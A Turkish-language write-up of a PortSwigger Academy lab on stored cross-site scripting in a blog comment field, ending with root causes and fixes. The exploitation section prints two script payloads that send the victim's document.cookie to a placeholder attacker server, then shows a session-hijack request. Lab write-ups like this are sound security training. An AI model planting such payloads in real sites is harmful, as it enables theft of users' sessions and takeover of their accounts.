---
title: "Exploiting cross-site scripting to steal cookies"
short_title: "XSS · cookie hırsızlığı"
slug: xss-steal-cookies
order: 25
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, stored-xss, cookie-theft, exploitation, owasp-a03]
description: "Blog yorum alanındaki stored XSS zafiyeti, kurbanın oturum çerezini saldırganın sunucusuna sızdırmak ve hesabı ele geçirmek için kullanılıyor."
tldr:
  vuln: "Yorum alanında stored XSS"
  impact: "Kurbanın oturum çerezinin çalınarak hesabın ele geçirilmesi"
  root_cause: "Yorum içeriğine çıktı kodlaması uygulanmıyor ve çerezler `HttpOnly` olarak işaretlenmemiş"
  fix: "HTML çıktı kodlama, `HttpOnly` çerez bayrağı, CSP"
---

## Senaryo

Blog uygulamasının yorum fonksiyonu stored XSS'e açık. Simüle edilmiş bir kurban düzenli olarak blog yazılarını görüntülüyor. Hedef, kurbanın oturum çerezini çalıp hesabını ele geçirmek.

## Keşif

Yorum alanına girilen HTML etiketleri herhangi bir filtreleme veya kodlama olmadan sayfada işleniyor:

```html
<b>test</b>
```

Kalın metin olarak görünür; bu da HTML enjeksiyonunun mümkün olduğunu doğrular.

## Analiz

Stored XSS zafiyeti doğrulandığına göre, saldırı iki aşamadan oluşur:

1. **Çerez sızdırma:** Kurbanın tarayıcısında çalışacak bir script, `document.cookie` değerini saldırganın kontrol ettiği bir sunucuya gönderir.
2. **Oturum devralma:** Ele geçirilen çerez ile kurbanın oturumu kullanılır.

Çerezin `HttpOnly` bayrağı taşımadığı doğrulanmalıdır; taşıyorsa `document.cookie` ile okunamaz. Bu labda çerezler `HttpOnly` değildir.

## İstismar

### 1. Çerezi sızdıran yorumu gönder

Burp Collaborator istemcisini açıp bir payload URL'i al veya exploit server'ı kullan. Ardından yorum olarak aşağıdaki script'i gönder:

```html
<script>
fetch('https://<BURP-COLLABORATOR-URL>', {
    method: 'POST',
    mode: 'no-cors',
    body: document.cookie
});
</script>
```

Alternatif olarak daha basit bir yönlendirme yaklaşımı:

```html
<script>
document.location = 'https://<EXPLOIT-SERVER>/log?' + document.cookie;
</script>
```

### 2. Çerezi yakala

Kurban blog yazısını görüntülediğinde script çalışır ve çerez Collaborator sunucusuna veya exploit server'ın erişim günlüklerine ulaşır:

```text
session=AbCdEf1234567890xYz...
```

### 3. Oturumu devral

Tarayıcıda veya Burp'te çerezi kurbanın oturum çereziyle değiştir:

```http
GET /my-account HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=AbCdEf1234567890xYz...
```

Kurbanın hesap sayfası yüklenir ve lab çözülür.

> **UYARI** Gerçek hedeflerde bu teknik yalnızca çerez `HttpOnly` değilse işe yarar. Modern uygulamaların çoğu `HttpOnly` bayrağını kullanır; bu durumda çerez doğrudan okunamaz, ancak XSS ile kurban adına istek göndermek hala mümkündür.
{: .warning }

## Kök neden

İki ayrı eksik bir arada:

1. **Stored XSS:** Yorum içeriği herhangi bir çıktı kodlaması uygulanmadan HTML'e yazılıyor.
2. **HttpOnly eksikliği:** Oturum çerezinde `HttpOnly` bayrağı yok; bu da JavaScript'in çereze erişmesine izin veriyor.

## Düzeltme

- Yorum içeriği HTML'e yazılırken **bağlam duyarlı çıktı kodlaması** uygulanmalı.
- Oturum çerezleri `HttpOnly` ve `Secure` bayrakları ile işaretlenmeli:

```http
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
```

- **Content Security Policy**, satır içi script'leri ve harici bağlantılara veri sızdırmayı engelleyebilir:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; connect-src 'self'
```

## Çıkarımlar

- Stored XSS, reflected XSS'ten daha tehlikelidir çünkü kurbanın özel bir bağlantıya tıklaması gerekmez; sayfayı ziyaret etmesi yeterlidir.
- `HttpOnly` çerez bayrağı XSS'i engellemez, ancak çerez hırsızlığını önleyerek etkisini azaltır.
- XSS'in asıl tehlikesi `alert()` değil; oturum devralma, kimlik bilgisi çalma ve kurban adına işlem yapma gibi gerçek saldırılardır.
